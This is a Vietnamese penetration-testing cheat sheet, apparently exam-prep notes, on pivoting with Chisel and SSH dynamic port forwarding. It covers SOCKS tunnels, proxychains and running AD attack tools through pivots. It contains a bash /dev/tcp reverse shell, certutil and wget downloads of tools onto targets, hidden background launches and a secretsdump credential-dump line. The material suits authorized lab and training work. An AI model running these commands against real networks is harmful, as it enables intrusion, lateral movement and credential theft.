# 16. CHISEL & SSH DYNAMIC PORT FORWARDING

> Mục tiêu: sau khi có shell/pivot, dựng SOCKS proxy hoặc forward port để:
> - Kali truy cập subnet nội bộ (nmap, nxc, impacket, certipy, bloodhound...).
> - Kali nhận reverse shell từ target qua pivot.
> - Kali truy cập AD (LDAP/Kerberos/SMB/RDP/WinRM/ADCS).
>
> Tool đã có sẵn:
> - `/home/kali/OnThi_2026/tools/chisel/chisel` (Linux)
> - `/home/kali/OnThi_2026/tools/chisel/chisel.exe` (Windows)
> - `source /home/kali/OnThi_2026/env.sh` -> `chisel` trong PATH.

## 1. Cài đặt / kiểm tra Chisel

### 1.1 Kiểm tra bản đã có

```bash
source /home/kali/OnThi_2026/env.sh
which chisel
chisel --version
chisel server --help | head -20
chisel client --help | head -30
```

### 1.2 Nếu cần tải lại

```bash
# Linux amd64
curl -fsSL -o /tmp/chisel.gz https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_linux_amd64.gz
gunzip -f /tmp/chisel.gz
chmod +x /tmp/chisel
sudo mv /tmp/chisel /usr/local/bin/chisel   # nếu có quyền

# Windows amd64
curl -fsSL -o /tmp/chisel.zip https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip
unzip -o /tmp/chisel.zip -d /tmp/chiselwin
# file: /tmp/chiselwin/chisel.exe
```

### 1.3 Chuyển Chisel sang target

```bash
# Kali phục vụ file
cd /home/kali/OnThi_2026/tools/chisel
python3 -m http.server 8000

# Linux target
wget http://<KALI>:8000/chisel -O /tmp/chisel
chmod +x /tmp/chisel
/tmp/chisel --version

# Windows target
certutil -urlcache -split -f http://<KALI>:8000/chisel.exe C:\Windows\Temp\chisel.exe
C:\Windows\Temp\chisel.exe --version

# Qua evil-winrm
upload /home/kali/OnThi_2026/tools/chisel/chisel.exe C:\Windows\Temp\chisel.exe
```

## 2. Chisel hoạt động thế nào?

- **Server** chạy trên Kali.
- **Client** chạy trên pivot (Linux/Windows).
- Client tạo kết nối HTTP/WebSocket ra server.
- Hai kiểu tunnel:
  1. **Remote (`R:...`)** - server (Kali) mở listener, traffic đi qua client ra target. Dùng cho **SOCKS** (`R:socks`) và **reverse port forward**.
  2. **Local (không có `R:`)** - client mở listener, traffic đi về server. Dùng cho **reverse shell listener trên pivot** (client nghe, chuyển về Kali).

> Chisel server cần `--reverse` nếu client dùng remote bắt đầu bằng `R:`.
> Server cần `--socks5` nếu muốn dùng `R:socks`.

## 3. Chisel - Reverse SOCKS (khuyến nghị cho subnet)

### 3.1 Khởi động

```bash
# Kali
source /home/kali/OnThi_2026/env.sh
chisel server -p 8000 --reverse --socks5
```

```bash
# Pivot Linux
wget http://<KALI>:8000/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client <KALI>:8000 R:socks

# Pivot Windows
C:\Windows\Temp\chisel.exe client <KALI>:8000 R:socks
```

Kali sẽ mở SOCKS5 tại `127.0.0.1:1080` (mặc định).

### 3.2 Kiểm tra

```bash
ss -tlnp | grep 1080
# hoặc
nc -zv 127.0.0.1 1080
```

### 3.3 Cấu hình proxychains

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
```

### 3.4 Dùng

```bash
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,5985 <INTERNAL_IP>
proxychains4 -q nxc smb <INTERNAL_IP> -u <USER> -p <PASS>
proxychains4 -q nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers
proxychains4 -q impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC>
proxychains4 -q certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable
proxychains4 -q bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
proxychains4 -q evil-winrm -i <WIN_IP> -u <USER> -p <PASS>
proxychains4 -q xfreerdp3 /v:<WIN_IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
```

**Lưu ý:** `nmap` qua proxychains chỉ dùng `-sT -Pn`, không `-sS`, không UDP.

## 4. Chisel - Forward 1 port

### 4.1 Kali -> target qua pivot (reverse port forward)

```bash
# Kali server
chisel server -p 8000 --reverse

# Pivot
chisel client <KALI>:8000 R:4445:<TARGET>:445
```

Kết quả: `Kali:4445` -> `TARGET:445`.

Ví dụ:

```bash
# SMB tới DC
chisel client <KALI>:8000 R:4445:<DC_IP>:445
nxc smb 127.0.0.1 -u user -p pass
# hoặc smbclient -L //127.0.0.1 -p 4445

# RDP
chisel client <KALI>:8000 R:3389:<WIN_IP>:3389
xfreerdp3 /v:127.0.0.1:3389 /u:user /p:pass /cert:ignore

# Web nội bộ
chisel client <KALI>:8000 R:8080:<WEB_IP>:80
curl http://127.0.0.1:8080/
```

### 4.2 Nhiều port cùng lúc

```bash
chisel client <KALI>:8000 \
  R:4445:<DC_IP>:445 \
  R:4389:<DC_IP>:389 \
  R:4088:<DC_IP>:88 \
  R:3389:<WIN_IP>:3389 \
  R:5985:<WIN_IP>:5985
```

### 4.3 Client local forward (pivot nghe -> Kali)

```bash
# Pivot nghe 0.0.0.0:4444, chuyển về Kali 127.0.0.1:4444
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444
```

Dùng cho reverse shell: target gọi về `<PIVOT_IP>:4444` -> Chisel -> Kali `127.0.0.1:4444` (nc listener).

## 5. Chisel - Reverse shell qua pivot

### 5.1 Cách 1: listener trên pivot (client local forward)

```bash
# Kali: nc listener
nc -lvnp 4444

# Kali: chisel server
chisel server -p 8000

# Pivot: mở 0.0.0.0:4444 -> Kali:4444
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444

# Target: gọi về pivot
bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
```

### 5.2 Cách 2: dùng Ligolo listener (nếu có Ligolo)

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

Target gọi về `<PIVOT_IP>:4444`.

### 5.3 Cách 3: SSH -R (nếu có SSH)

```bash
# Kali
ssh -R 0.0.0.0:4444:127.0.0.1:4444 user@<PIVOT> -N -f
# nếu GatewayPorts tắt, trên pivot:
socat TCP-LISTEN:4444,fork TCP:127.0.0.1:4444 &
```

## 6. Chisel - Auth, TLS, fingerprint

### 6.1 Auth đơn giản

```bash
# Kali
chisel server -p 8000 --reverse --socks5 --auth user:pass

# Pivot
chisel client --auth user:pass <KALI>:8000 R:socks
```

### 6.2 TLS

```bash
# Kali (tự tạo cert hoặc dùng cert có sẵn)
chisel server -p 8000 --reverse --socks5 --tls-key key.pem --tls-cert cert.pem

# Pivot
chisel client https://<KALI>:8000 R:socks
```

### 6.3 Fingerprint (chống MITM)

```bash
# Kali: server in ra fingerprint khi khởi động
chisel server -p 8000 --reverse --socks5

# Pivot
chisel client --fingerprint <FINGERPRINT> <KALI>:8000 R:socks
```

## 7. Chisel - Chạy nền & log

```bash
# Linux
nohup /tmp/chisel client <KALI>:8000 R:socks >/tmp/chisel.log 2>&1 &

# Windows (cmd)
start /b C:\Windows\Temp\chisel.exe client <KALI>:8000 R:socks

# PowerShell
Start-Process -FilePath C:\Windows\Temp\chisel.exe -ArgumentList 'client','<KALI>:8000','R:socks' -WindowStyle Hidden
```

Kiểm tra:

```bash
ps aux | grep chisel
ss -tlnp | grep -E '1080|8000'
```

## 8. SSH Dynamic Port Forwarding (`ssh -D`)

### 8.1 Cài đặt / chuẩn bị

SSH client có sẵn trên Kali (`/usr/bin/ssh`). `sshpass` có tại `tools/bin`:

```bash
source /home/kali/OnThi_2026/env.sh
which ssh sshpass
ssh -V
```

### 8.2 Một lớp

```bash
ssh -D 1080 -N -f user@<PIVOT>
# có key
ssh -i /home/kali/id_rsa -D 1080 -N -f user@<PIVOT>
# có mật khẩu
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -D 1080 -N -f user@<PIVOT>
```

Kiểm tra:

```bash
ss -tlnp | grep 1080
```

### 8.3 Hai lớp (SOCKS chain)

```bash
# Lớp 1
ssh -D 1080 -N -f user1@<PIVOT1>

# Lớp 2: qua pivot1, mở SOCKS 1081
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>

# Nếu dùng sshpass:
sshpass -p 'pass2' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'pass1' ssh -o StrictHostKeyChecking=no -W %h:%p user1@<PIVOT1>" \
  -D 1081 -N -f user2@<PIVOT2>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

### 8.4 ProxyJump (`-J`)

```bash
ssh -J user1@<PIVOT1> user2@<PIVOT2>
ssh -J user1@<PIVOT1> -D 1080 -N -f user2@<PIVOT2>
scp -J user1@<PIVOT1> file user2@<PIVOT2>:/tmp/
```

### 8.5 SSH config cho nhiều pivot

`~/.ssh/config`:

```
Host pivot1
    HostName 192.168.88.132
    User user1
    IdentityFile ~/.ssh/id_rsa
    StrictHostKeyChecking no
    UserKnownHostsFile /dev/null

Host pivot2
    HostName 10.10.10.20
    User user2
    ProxyJump pivot1
    StrictHostKeyChecking no
    UserKnownHostsFile /dev/null

Host dc
    HostName 10.10.20.10
    User user
    ProxyJump pivot2
```

Dùng:

```bash
ssh -D 1080 -N -f pivot2
ssh -L 445:dc:445 -N -f pivot2
```

### 8.6 Tuỳ chọn hữu ích

```bash
ssh -D 1080 -N -f \
  -o ExitOnForwardFailure=yes \
  -o ServerAliveInterval=30 \
  -o ServerAliveCountMax=3 \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  user@<PIVOT>
```

- `ExitOnForwardFailure=yes`: thoát nếu không mở được port.
- `ServerAliveInterval`: giữ kết nối.
- `-N`: không mở shell.
- `-f`: chạy nền.
- `-g`: cho phép máy khác dùng SOCKS (cẩn thận).
- `-D 0.0.0.0:1080`: bind ra mọi interface (cẩn thận).

### 8.7 Dùng SOCKS với tool

```bash
# proxychains
proxychains4 -q nmap -sT -Pn -p- <TARGET>
proxychains4 -q nxc smb <TARGET> -u user -p pass
proxychains4 -q certipy-ad find -u user@domain -p pass -dc-ip <DC> -vulnerable
proxychains4 -q evil-winrm -i <WIN_IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<WIN_IP> /u:user /p:pass /cert:ignore

# curl
curl --socks5-hostname 127.0.0.1:1080 http://<TARGET>/
# Firefox: Settings -> Network -> SOCKS5 127.0.0.1:1080 + Proxy DNS
```

### 8.8 SSH -D qua Chisel (khi SSH không tới trực tiếp)

```bash
# Pivot: chisel client -> Kali:8000 0.0.0.0:2222:127.0.0.1:22
# hoặc Chisel forward SSH port
chisel client <KALI>:8000 R:2222:<TARGET>:22
# Kali:
ssh -p 2222 user@127.0.0.1 -D 1080 -N -f
```

## 9. Chisel vs SSH -D vs Ligolo

| Tiêu chí | Chisel | SSH -D | Ligolo-ng |
|---|---|---|---|
| Cần SSH trên pivot | Không | Có | Không |
| Chạy trên Windows pivot | Có (`chisel.exe`) | Cần OpenSSH/plink | Có (`agent.exe`) |
| Toàn subnet (không proxychains) | Không (SOCKS) | Không (SOCKS) | **Có (tun)** |
| SOCKS5 | Có (`R:socks`) | Có (`-D`) | Có (`listener` + socks?) |
| Reverse shell listener | Có (client local forward) | Có (`-R`) | Có (`listener_add`) |
| UDP | Có (`udpsocks`) | Hạn chế | Có |
| Dễ dùng | Trung bình | Dễ | Trung bình |
| Khuyến nghị | Khi không có SSH | Khi có SSH | Khi muốn scan toàn subnet |

## 10. Lỗi thường gặp

| Lỗi | Nguyên nhân / cách xử lý |
|---|---|
| `connection refused` khi client kết nối server | Server chưa chạy, sai IP/port, firewall |
| `R:socks` không mở | Server thiếu `--reverse` hoặc `--socks5` |
| `chisel: address already in use` | Port 1080/8000 đang dùng; đổi port |
| `ssh: connect to host ...` | Sai IP/port/user; kiểm tra `ssh -v` |
| `channel 2: open failed: administratively prohibited` | `AllowTcpForwarding no` trên sshd pivot |
| `-R 0.0.0.0` không bind | `GatewayPorts no`; dùng socat hoặc Ligolo |
| `proxychains` không kết nối | SOCKS port sai, thiếu `strict_chain`, `proxy_dns` |
| `nmap` qua proxychains lỗi | Dùng `-sT -Pn`, không `-sS`/UDP |
| DNS không phân giải qua SOCKS | Bật `proxy_dns`; dùng `--socks5-hostname`; thêm `/etc/hosts` |
| Reverse shell không về | Kiểm tra listener, `LHOST` = IP pivot/tun, Chisel local forward |
| Kerberos lỗi | Đồng bộ giờ (`ntpdate`/`faketime`), `-dc-ip`, `/etc/hosts` |

## 11. Quick card

```bash
# Chisel reverse SOCKS
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
# -> socks5 127.0.0.1:1080

# Chisel forward port
chisel server -p 8000 --reverse
chisel client <KALI>:8000 R:4445:<TARGET>:445
# -> 127.0.0.1:4445 -> TARGET:445

# Chisel reverse shell listener
chisel server -p 8000
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444
# -> target gọi PIVOT:4444 -> Kali:4444

# SSH -D
ssh -D 1080 -N -f user@<PIVOT>
# -> proxychains: socks5 127.0.0.1 1080

# SSH -D 2 lớp
ssh -D 1080 -N -f user1@<PIVOT1>
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>
# -> proxychains: socks5 1080 + socks5 1081
```
